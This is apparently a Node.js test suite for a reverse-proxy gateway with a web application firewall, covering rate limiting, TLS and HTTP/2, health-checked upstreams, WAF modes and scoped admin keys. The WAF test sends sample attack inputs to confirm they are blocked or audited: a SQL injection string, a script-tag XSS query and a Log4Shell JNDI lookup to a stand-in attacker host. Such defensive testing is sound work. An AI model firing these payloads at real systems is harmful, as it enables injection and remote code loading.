import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import https from 'node:https';
import http2 from 'node:http2';
import net from 'node:net';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

import { createShieldServer } from '../server.js';
import { MemoryStorage } from '../modules/storage.js';
import { MemoryRateStore, RedisRateStore } from '../modules/rateStore.js';
import { validateConfig } from '../modules/configValidator.js';

const ADMIN_KEY = 'edge-test-admin-key-999999999999';
const READONLY_KEY = 'edge-test-readonly-key-888888888';
const ALICE_KEY = 'edge-test-alice-admin-key-777777';

function listen(server) {
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => resolve(server.address().port));
  });
}

function close(server) {
  return new Promise((resolve) => { server.close(resolve); server.closeAllConnections?.(); });
}

function httpReq(port, reqPath, { method = 'GET', headers = {}, body = null } = {}) {
  return new Promise((resolve, reject) => {
    const r = http.request({ host: '127.0.0.1', port, path: reqPath, method, headers }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => {
        const buf = Buffer.concat(chunks);
        resolve({ status: res.statusCode, headers: res.headers, text: buf.toString('utf8') });
      });
    });
    r.on('error', reject);
    if (body) r.write(body);
    r.end();
  });
}

function httpsReq(port, reqPath, { method = 'GET', headers = {}, body = null } = {}) {
  return new Promise((resolve, reject) => {
    const r = https.request(
      { host: '127.0.0.1', port, path: reqPath, method, headers, rejectUnauthorized: false },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const buf = Buffer.concat(chunks);
          resolve({ status: res.statusCode, headers: res.headers, text: buf.toString('utf8') });
        });
      }
    );
    r.on('error', reject);
    if (body) r.write(body);
    r.end();
  });
}

function generateSelfSignedCert(cn = 'localhost') {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ws-tls-'));
  const keyPath = path.join(dir, 'key.pem');
  const certPath = path.join(dir, 'cert.pem');
  execFileSync('openssl', [
    'req', '-x509', '-newkey', 'rsa:2048', '-nodes',
    '-keyout', keyPath, '-out', certPath,
    '-days', '1', '-subj', `/CN=${cn}`,
  ], { stdio: 'ignore' });
  return { dir, keyPath, certPath };
}

// Minimal RESP2 TCP server implementing INCR and PEXPIRE for RedisRateStore verification
function startMockRedisServer() {
  const counts = new Map();
  const srv = net.createServer((sock) => {
    let buf = '';
    sock.on('data', (chunk) => {
      buf += chunk.toString('utf8');
      while (buf.length > 0) {
        if (!buf.startsWith('*')) break;
        const lines = buf.split('\r\n');
        const argc = Number(lines[0].slice(1));
        if (lines.length < 1 + argc * 2 + 1) break;
        const args = [];
        for (let i = 0; i < argc; i++) {
          args.push(lines[2 + i * 2]);
        }
        const consumed = lines.slice(0, 1 + argc * 2).join('\r\n').length + 2;
        buf = buf.slice(consumed);

        const cmd = String(args[0] || '').toUpperCase();
        if (cmd === 'INCR') {
          const next = (counts.get(args[1]) || 0) + 1;
          counts.set(args[1], next);
          sock.write(`:${next}\r\n`);
        } else if (cmd === 'PEXPIRE') {
          sock.write(':1\r\n');
        } else if (cmd === 'AUTH') {
          sock.write('+OK\r\n');
        } else {
          sock.write('+OK\r\n');
        }
      }
    });
  });
  return { srv, counts };
}

test('distributed rate limiting: enforces exact cross-replica budget over MemoryRateStore and RedisRateStore (RESP2)', async (t) => {
  const backend = http.createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end('{"ok":true}');
  });
  const backendPort = await listen(backend);
  t.after(() => close(backend));

  // 1) Shared MemoryRateStore across 2 replicas with maxRequests = 3
  const sharedStore = new MemoryRateStore();
  const cfg = {
    listenPort: 0,
    trustProxy: true,
    upstream: { host: '127.0.0.1', port: backendPort },
    rateLimits: {
      default: { windowMs: 60_000, maxRequests: 3 },
      strict: { windowMs: 60_000, maxRequests: 2, paths: ['/login'], perAccount: true },
    },
    botProtection: { enabled: false },
    waf: { enabled: false },
  };
  const env = { SHIELD_ADMIN_KEY: ADMIN_KEY, SHIELD_SECRET: 'secret-1234567890123456' };
  const r1 = await createShieldServer({ config: cfg, storage: new MemoryStorage(), rateStore: sharedStore, env });
  const r2 = await createShieldServer({ config: cfg, storage: new MemoryStorage(), rateStore: sharedStore, env });
  const p1 = await listen(r1.server);
  const p2 = await listen(r2.server);
  t.after(async () => {
    await r1.close();
    await r2.close();
    await sharedStore.close();
  });

  // 2 requests on replica 1 + 1 request on replica 2 = 3 allowed; 4th on replica 2 = 429!
  assert.equal((await httpReq(p1, '/ping', { headers: { 'x-forwarded-for': '198.51.100.1' } })).status, 200);
  assert.equal((await httpReq(p1, '/ping', { headers: { 'x-forwarded-for': '198.51.100.1' } })).status, 200);
  assert.equal((await httpReq(p2, '/ping', { headers: { 'x-forwarded-for': '198.51.100.1' } })).status, 200);
  assert.equal((await httpReq(p2, '/ping', { headers: { 'x-forwarded-for': '198.51.100.1' } })).status, 429);

  // 2) RedisRateStore over real TCP RESP2 protocol
  const { srv: redisSrv } = startMockRedisServer();
  const redisPort = await listen(redisSrv);
  const redisStore = new RedisRateStore(`redis://127.0.0.1:${redisPort}`);
  t.after(async () => {
    await redisStore.close();
    await close(redisSrv);
  });

  const h1 = await redisStore.hit('default:10.0.0.5', 60_000);
  const h2 = await redisStore.hit('default:10.0.0.5', 60_000);
  assert.equal(h1.count, 1);
  assert.equal(h2.count, 2);
});

test('edge networking: HTTP/2 + TLS hot cert reload, HTTP->HTTPS 308 + ACME HTTP-01, HTTPS upstream, weights, and active health checks', async (t) => {
  const cert1 = generateSelfSignedCert('v1.webshield.local');
  const cert2 = generateSelfSignedCert('v2.webshield.local');
  const acmeDir = fs.mkdtempSync(path.join(os.tmpdir(), 'ws-acme-'));
  fs.mkdirSync(path.join(acmeDir, '.well-known', 'acme-challenge'), { recursive: true });
  fs.writeFileSync(path.join(acmeDir, '.well-known', 'acme-challenge', 'test-token-123'), 'acme-key-auth-ok');

  t.after(() => {
    fs.rmSync(cert1.dir, { recursive: true, force: true });
    fs.rmSync(cert2.dir, { recursive: true, force: true });
    fs.rmSync(acmeDir, { recursive: true, force: true });
  });

  // HTTPS upstream backend
  const httpsBackend = https.createServer(
    { key: fs.readFileSync(cert1.keyPath), cert: fs.readFileSync(cert1.certPath) },
    (req, res) => {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ upstream: 'https-backend', path: req.url }));
    }
  );
  const httpsBackendPort = await listen(httpsBackend);
  t.after(() => close(httpsBackend));

  // Weighted canary backends + toggleable active health check
  let primaryHealthy = false;
  let hitsA = 0;
  let hitsB = 0;
  const backendA = http.createServer((req, res) => {
    if (req.url === '/health') {
      res.writeHead(primaryHealthy ? 200 : 503);
      return res.end(primaryHealthy ? 'ok' : 'down');
    }
    hitsA++;
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end('{"backend":"A"}');
  });
  const backendB = http.createServer((req, res) => {
    if (req.url === '/health') {
      res.writeHead(200);
      return res.end('ok');
    }
    hitsB++;
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end('{"backend":"B"}');
  });
  const portA = await listen(backendA);
  const portB = await listen(backendB);
  t.after(async () => {
    await close(backendA);
    await close(backendB);
  });

  const cfg = {
    listenPort: 0,
    tls: {
      enabled: true,
      http2: true,
      certPath: cert1.certPath,
      keyPath: cert1.keyPath,
      redirectHttpPort: 0,
      publicPort: 8443,
      acmeWebroot: acmeDir,
    },
    upstream: { host: '127.0.0.1', port: httpsBackendPort, protocol: 'https', rejectUnauthorized: false },
    upstreams: [
      {
        name: 'canary-pool',
        pathPrefix: '/canary',
        stripPrefix: true,
        targets: [
          { host: '127.0.0.1', port: portA, weight: 3 },
          { host: '127.0.0.1', port: portB, weight: 1 },
        ],
        healthCheck: { path: '/health', intervalMs: 120, timeoutMs: 500, expectedStatus: 200 },
      },
    ],
    rateLimits: { default: { windowMs: 60_000, maxRequests: 200 } },
    botProtection: { enabled: false },
    waf: { enabled: false },
  };

  const shield = await createShieldServer({
    config: cfg,
    storage: new MemoryStorage(),
    env: { SHIELD_ADMIN_KEY: ADMIN_KEY, SHIELD_SECRET: 'secret-1234567890123456' },
  });
  const tlsPort = await listen(shield.server);
  const httpRedirectPort = await listen(shield.redirectServer);
  t.after(() => shield.close());

  // 1) HTTP->HTTPS 308 redirect + ACME HTTP-01 challenge serving
  const rAcme = await httpReq(httpRedirectPort, '/.well-known/acme-challenge/test-token-123');
  assert.equal(rAcme.status, 200);
  assert.equal(rAcme.text, 'acme-key-auth-ok');

  const rRedir = await httpReq(httpRedirectPort, '/hello?a=1', { headers: { host: 'example.com' } });
  assert.equal(rRedir.status, 308);
  assert.equal(rRedir.headers.location, 'https://example.com:8443/hello?a=1');

  // 2) HTTP/2 client talking to TLS gateway -> HTTPS upstream backend
  const h2Client = http2.connect(`https://127.0.0.1:${tlsPort}`, { rejectUnauthorized: false });
  const h2Res = await new Promise((resolve, reject) => {
    const req = h2Client.request({ ':path': '/secure-test' });
    let data = '';
    let status = 0;
    req.on('response', (h) => { status = h[':status']; });
    req.on('data', (c) => { data += c.toString('utf8'); });
    req.on('end', () => resolve({ status, data }));
    req.on('error', reject);
    req.end();
  });
  h2Client.close();
  assert.equal(h2Res.status, 200);
  assert.equal(JSON.parse(h2Res.data).upstream, 'https-backend');

  // 3) Zero-downtime TLS cert hot reload via reloadConfig()
  await shield.reloadConfig({
    ...cfg,
    tls: { ...cfg.tls, certPath: cert2.certPath, keyPath: cert2.keyPath },
  });
  const rAfterCertReload = await httpsReq(tlsPort, '/after-reload');
  assert.equal(rAfterCertReload.status, 200);

  // 4) Active health check: backendA starts unhealthy (503), so 100% of requests route to backendB
  await new Promise((r) => setTimeout(r, 180));
  hitsA = 0;
  hitsB = 0;
  for (let i = 0; i < 4; i++) {
    const r = await httpsReq(tlsPort, '/canary/ping');
    assert.equal(r.status, 200);
  }
  assert.equal(hitsA, 0, 'Unhealthy backendA should receive 0 traffic via active health check');
  assert.equal(hitsB, 4);

  // Recover backendA -> weighted 3:1 split resumes (3 hits to A, 1 hit to B out of 4)
  primaryHealthy = true;
  await new Promise((r) => setTimeout(r, 220));
  hitsA = 0;
  hitsB = 0;
  for (let i = 0; i < 4; i++) {
    const r = await httpsReq(tlsPort, '/canary/ping');
    assert.equal(r.status, 200);
  }
  assert.equal(hitsA, 3, 'Weighted 3:1 routing should send 3 of 4 requests to backendA');
  assert.equal(hitsB, 1, 'Weighted 3:1 routing should send 1 of 4 requests to backendB');
});

test('WAF audit mode, per-route overrides, and header/Log4Shell inspection', async (t) => {
  const backend = http.createServer((req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ ok: true, url: req.url }));
  });
  const backendPort = await listen(backend);
  t.after(() => close(backend));

  const storage = new MemoryStorage();
  const cfg = {
    listenPort: 0,
    upstream: { host: '127.0.0.1', port: backendPort },
    rateLimits: { default: { windowMs: 60_000, maxRequests: 200 } },
    botProtection: { enabled: false },
    waf: {
      enabled: true,
      mode: 'block',
      auditHeader: true,
      inspectHeaders: true,
      strikesBeforeBan: 10,
      routeOverrides: [
        { path: '/api/legacy', mode: 'audit' },
        { path: '/api/notes', disableRules: ['sqli'] },
      ],
    },
  };
  const shield = await createShieldServer({
    config: cfg,
    storage,
    env: { SHIELD_ADMIN_KEY: ADMIN_KEY, SHIELD_SECRET: 'secret-1234567890123456' },
  });
  const port = await listen(shield.server);
  t.after(() => shield.close());

  // 1) /api/legacy is in audit mode: SQLi passes through (200), sets X-Shield-Waf-Audit, logs waf_audit
  const rAudit = await httpReq(port, '/api/legacy?q=1+UNION+SELECT+1');
  assert.equal(rAudit.status, 200);
  assert.equal(rAudit.headers['x-shield-waf-audit'], 'sqli_union_select');
  assert.equal(shield.metrics.wafAudited, 1);

  // 2) /api/notes disables only SQLi: SQLi body passes, XSS query still blocks (403)
  const rNotesSqli = await httpReq(port, '/api/notes', {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: 'Tutorial on UNION SELECT queries',
  });
  assert.equal(rNotesSqli.status, 200);

  const rNotesXss = await httpReq(port, '/api/notes?q=%3Cscript%3Ealert(1)%3C/script%3E');
  assert.equal(rNotesXss.status, 403);

  // 3) Header inspection catches Log4Shell in User-Agent
  const rLog4j = await httpReq(port, '/normal', {
    headers: { 'user-agent': '${jndi:ldap://attacker.invalid/a}' },
  });
  assert.equal(rLog4j.status, 403);
});

test('config validation rejects broken reloads safely; scoped operator keys enforce readonly vs admin + audit actor', async (t) => {
  const backend = http.createServer((req, res) => {
    res.writeHead(200);
    res.end('ok');
  });
  const backendPort = await listen(backend);
  t.after(() => close(backend));

  // Direct validator unit check
  const bad = validateConfig({ listenPort: 99999, waf: { mode: 'invalid' } });
  assert.equal(bad.valid, false);
  assert.ok(bad.errors.length >= 2);

  const storage = new MemoryStorage();
  const cfg = {
    listenPort: 0,
    upstream: { host: '127.0.0.1', port: backendPort },
    rateLimits: { default: { windowMs: 60_000, maxRequests: 200 } },
    botProtection: { enabled: false },
    waf: { enabled: false },
    admin: {
      keys: [{ name: 'ops-alice', key: ALICE_KEY, role: 'admin' }],
    },
  };
  const shield = await createShieldServer({
    config: cfg,
    storage,
    env: {
      SHIELD_ADMIN_KEY: ADMIN_KEY,
      SHIELD_READONLY_KEY: READONLY_KEY,
      SHIELD_SECRET: 'secret-1234567890123456',
    },
  });
  const port = await listen(shield.server);
  t.after(() => shield.close());

  // 1) Readonly key can read stats & metrics, cannot mutate (403)
  const rRoStats = await httpReq(port, '/_shield/api/stats', { headers: { 'x-shield-admin': READONLY_KEY } });
  assert.equal(rRoStats.status, 200);
  assert.equal(JSON.parse(rRoStats.text).operator.role, 'readonly');

  const rRoMetrics = await httpReq(port, '/_shield/metrics', { headers: { 'x-shield-admin': READONLY_KEY } });
  assert.equal(rRoMetrics.status, 200);

  const rRoBan = await httpReq(port, '/_shield/api/blocked', {
    method: 'POST',
    headers: { 'x-shield-admin': READONLY_KEY, 'content-type': 'application/json' },
    body: JSON.stringify({ ip: '198.51.100.99' }),
  });
  assert.equal(rRoBan.status, 403);

  const rRoPurge = await httpReq(port, '/_shield/purge', {
    method: 'POST',
    headers: { 'x-shield-admin': READONLY_KEY, 'content-type': 'application/json' },
    body: JSON.stringify({ all: true }),
  });
  assert.equal(rRoPurge.status, 403);

  // 2) Named admin key (ops-alice) can ban and logs actor name in events
  const rAliceBan = await httpReq(port, '/_shield/api/blocked', {
    method: 'POST',
    headers: { 'x-shield-admin': ALICE_KEY, 'content-type': 'application/json' },
    body: JSON.stringify({ ip: '198.51.100.99', reason: 'abuse' }),
  });
  assert.equal(rAliceBan.status, 201);
  assert.equal(JSON.parse(rAliceBan.text).actor, 'ops-alice');
  assert.ok(storage.events.some((e) => e.details && e.details.includes('[actor: ops-alice]')));

  // 3) Invalid hot reload returns 400 and preserves live healthy config
  const rBadReload = await httpReq(port, '/_shield/api/reload', {
    method: 'POST',
    headers: { 'x-shield-admin': ALICE_KEY, 'content-type': 'application/json' },
    body: JSON.stringify({ upstream: { host: '127.0.0.1', port: 99999 } }),
  });
  assert.equal(rBadReload.status, 400);
  const rStillHealthy = await httpReq(port, '/health-check');
  assert.equal(rStillHealthy.status, 200);
});
